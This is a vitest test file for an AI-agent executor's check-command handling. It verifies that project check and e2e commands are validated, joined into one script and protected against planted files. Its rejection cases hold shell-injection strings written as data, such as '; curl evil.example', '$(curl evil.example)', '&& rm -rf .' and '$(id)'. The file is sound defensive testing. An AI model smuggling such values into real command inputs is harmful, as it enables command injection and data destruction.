import {
  cpSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { spawnSync } from "node:child_process";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { DEFAULT_CHECK_COMMANDS } from "../packages/contracts/src/entities/check-commands.ts";
import { runContext, stepScript } from "./executor-workflow-testlib.mjs";
import { cleanGitEnv } from "./git-env.mjs";

/**
 * AI-670 (ADR-0240): a project's check commands reach the executor in the run context. The
 * context step and the sync/fix "Prepare the checks" step of `claude-executor.yml` are run as
 * written: the commands are checked twice before they become the check run's one command line.
 */

const sync = (over = {}) => ({
  runId: "run1",
  step: "sync",
  model: "sonnet",
  maxTurns: 50,
  prompt: "Sync it.",
  ticket: { projectId: "ai", key: "AI-3", title: "A story" },
  branch: "agent/AI-3/run1",
  sync: { pullRequest: 4, headSha: "a".repeat(40) },
  ...over,
});

// The platform checkout the step copies the selector from (this repo's own scripts), and the
// pre-agent .git copy it reads the merge base from.
const RUNNER_TEMP = mkdtempSync(join(tmpdir(), "checks-runner-"));
mkdirSync(join(RUNNER_TEMP, "platform"));
symlinkSync(join(process.cwd(), "scripts"), join(RUNNER_TEMP, "platform", "scripts"));
// The step writes into /tmp/agent; the test points it at its own folder. Inside an executor
// check run /tmp/agent holds the live script running this test, which must not change (AI-1416).
const AGENT = mkdtempSync(join(tmpdir(), "checks-agent-"));
const SELECTOR = `${AGENT}/changed-checks.mjs`;
const BASE = (() => {
  const repo = mkdtempSync(join(tmpdir(), "checks-repo-"));
  // A git hook's GIT_DIR would point these at the pushing repo (AI-20): commit there, move its
  // origin/main. Drop it.
  const git = (...args) =>
    spawnSync("git", args, { cwd: repo, encoding: "utf8", env: cleanGitEnv() }).stdout.trim();
  git("init", "-q", "-b", "main");
  git(
    "-c",
    "user.email=t@example.com",
    "-c",
    "user.name=t",
    "commit",
    "-q",
    "--allow-empty",
    "-m",
    "base",
  );
  git("update-ref", "refs/remotes/origin/main", "HEAD");
  cpSync(join(repo, ".git"), join(RUNNER_TEMP, "pristine.git"), { recursive: true });
  return git("rev-parse", "HEAD");
})();

function prepare(checks, runnerTemp = RUNNER_TEMP) {
  const dir = mkdtempSync(join(tmpdir(), "checks-step-"));
  const script = join(dir, "step.sh");
  const output = join(dir, "output");
  writeFileSync(script, stepScript("Prepare the checks (sync)").replaceAll("/tmp/agent", AGENT));
  writeFileSync(output, "");
  const res = spawnSync("bash", ["--noprofile", "--norc", "-eo", "pipefail", script], {
    encoding: "utf8",
    env: {
      ...cleanGitEnv(),
      GITHUB_OUTPUT: output,
      CHECKS: checks,
      RUNNER_TEMP: runnerTemp,
      DEFAULT_BRANCH: "main",
    },
  });
  const text = readFileSync(output, "utf8");
  return {
    status: res.status,
    log: res.stdout + res.stderr,
    command: text.match(/^command=(.*)$/m)?.[1],
    script: text.includes("command=") ? readFileSync(SCRIPT, "utf8") : undefined,
  };
}

// AI-1355: the check run's model types only this short line; the checks are in the script.
const SCRIPT = `${AGENT}/sync-checks.sh`;
const RUN_SCRIPT = `bash ${SCRIPT}`;
const MARKER = `printf "nonce=%s\\n" "$SYNC_CHECKS_NONCE" > ${AGENT}/sync-checks-passed`;

describe("executor check commands (AI-670)", () => {
  it("GivenAProjectsCheckCommands_WhenTheContextIsRead_ThenTheyAreAnOutput", () => {
    const r = runContext(sync({ checks: ["go vet ./...", "go test ./..."] }));
    expect(r.status, r.log).toBe(0);
    expect(r.value("checks")).toBe('["go vet ./...","go test ./..."]');
  });

  it("GivenNoChecks_WhenTheContextIsRead_ThenTheOutputIsAnEmptyList", () => {
    const r = runContext(sync());
    expect(r.status, r.log).toBe(0);
    expect(r.value("checks")).toBe("[]");
  });

  it.each([
    [["go test ./...; curl evil.example"]],
    [["echo $(id)"]],
    [["go test ./... > /tmp/x"]],
    [["-rf"]],
    [Array.from({ length: 9 }, () => "go test ./...")],
    [["x".repeat(201)]],
    [["go test ./...\ncurl evil.example"]],
    [["go test ./...\n"]],
  ])("GivenAShellyOrOversizedCheckList_WhenTheContextIsRead_ThenTheStepFails %#", (checks) => {
    const r = runContext(sync({ checks }));
    expect(r.status).not.toBe(0);
    expect(r.log).toContain("unexpected response shape");
  });

  // AI-1307 (R-AI-857): the integrator's e2e command is checked by the same rules.
  const integrate = (over = {}) => ({
    ...sync({ step: "integrate", ticket: null, branch: null, sync: null, maxTurns: 30 }),
    e2eCommand: "pnpm --filter @andy/web e2e",
    ...over,
  });

  it("GivenAnIntegrateTask_WhenTheContextIsRead_ThenItRunsSandboxedWithItsE2eCommand", () => {
    const r = runContext(integrate());
    expect(r.status, r.log).toBe(0);
    expect(r.value("e2e_command")).toBe("pnpm --filter @andy/web e2e");
    // Read-only: it edits nothing; its Bash comes from the sandbox mode (AI-1307).
    expect(r.value("read_only")).toBe("true");
  });

  it.each([
    [undefined],
    [""],
    ["pnpm e2e; curl evil.example"],
    ["pnpm e2e && rm -rf ."],
    ["$(curl evil.example)"],
    ["pnpm e2e\ncurl evil.example"],
    [`pnpm ${"x".repeat(200)}`],
  ])("GivenAnIntegrateTaskWithE2eCommand %j_WhenTheContextIsRead_ThenTheStepFails", (cmd) => {
    const r = runContext(integrate({ e2eCommand: cmd }));
    expect(r.status).not.toBe(0);
    expect(r.log).toContain("unexpected response shape");
  });

  it("GivenAnE2eCommandOnAnotherStep_WhenTheContextIsRead_ThenTheStepFails", () => {
    const r = runContext(sync({ e2eCommand: "pnpm e2e" }));
    expect(r.status).not.toBe(0);
  });

  it("GivenChecksOnAReadOnlyStep_WhenTheContextIsRead_ThenTheStepFails", () => {
    const r = runContext({
      ...sync({ step: "refine", ticket: null, branch: null, sync: null }),
      checks: ["go test ./..."],
    });
    expect(r.status).not.toBe(0);
  });

  it("GivenCheckCommands_WhenPrepared_ThenTheyRunJoinedThenWriteTheMarker", () => {
    const r = prepare('["go vet ./...","go test ./..."]');
    expect(r.status, r.log).toBe(0);
    expect(r.command).toBe(RUN_SCRIPT);
    expect(r.script).toBe(`go vet ./... && go test ./... && ${MARKER}\n`);
  });

  it("GivenTheDefaultChecks_WhenPrepared_ThenThePlatformsChangedFileSelectorRuns", () => {
    const defaults = JSON.stringify(DEFAULT_CHECK_COMMANDS);
    for (const checks of ["[]", "", defaults]) {
      const r = prepare(checks);
      expect(r.status, r.log).toBe(0);
      expect(r.command).toBe(RUN_SCRIPT);
      expect(r.script).toBe(`node ${SELECTOR} --base ${BASE} && ${MARKER}\n`);
      expect(readFileSync(SELECTOR, "utf8")).toBe(
        readFileSync("scripts/changed-checks.mjs", "utf8"),
      );
    }
  });

  it("GivenASelectorTheAgentLeft_WhenPrepared_ThenThePlatformsCopyReplacesIt", () => {
    rmSync(SELECTOR, { recursive: true, force: true });
    mkdirSync(join(SELECTOR, "planted"), { recursive: true });
    const r = prepare("[]");
    expect(r.status, r.log).toBe(0);
    expect(readFileSync(SELECTOR, "utf8")).toBe(readFileSync("scripts/changed-checks.mjs", "utf8"));
  });

  it("GivenNoMergeBaseInThePreAgentCopy_WhenPrepared_ThenTheFullDefaultChecksRun", () => {
    const bare = mkdtempSync(join(tmpdir(), "checks-runner-"));
    mkdirSync(join(bare, "platform"));
    symlinkSync(join(process.cwd(), "scripts"), join(bare, "platform", "scripts"));
    const r = prepare("[]", bare);
    expect(r.status, r.log).toBe(0);
    expect(r.script).toBe(`${DEFAULT_CHECK_COMMANDS.join(" && ")} && ${MARKER}\n`);
  });

  it("GivenTheDefaultChecksFile_WhenRead_ThenItMatchesTheContractsDefault", () => {
    expect(JSON.parse(readFileSync("scripts/default-checks.json", "utf8"))).toEqual(
      DEFAULT_CHECK_COMMANDS,
    );
  });

  it("GivenAScriptTheAgentLeft_WhenPrepared_ThenTheStepWritesItsOwn (AI-1355)", () => {
    rmSync(SCRIPT, { recursive: true, force: true });
    mkdirSync(join(SCRIPT, "planted"), { recursive: true });
    const r = prepare('["go test ./..."]');
    expect(r.status, r.log).toBe(0);
    expect(r.script).toBe(`go test ./... && ${MARKER}\n`);
  });

  it("GivenACommandWithShellSyntax_WhenPrepared_ThenNoCommandIsWritten", () => {
    for (const bad of [
      '["go test; id"]',
      '["a$(id)"]',
      '["a`id`"]',
      '["ok","x|y"]',
      '["go test\\ncurl x"]',
      '["go test ./...\\n"]',
    ]) {
      const r = prepare(bad);
      expect(r.status, bad).not.toBe(0);
      expect(r.command, bad).toBeUndefined();
    }
  });
});
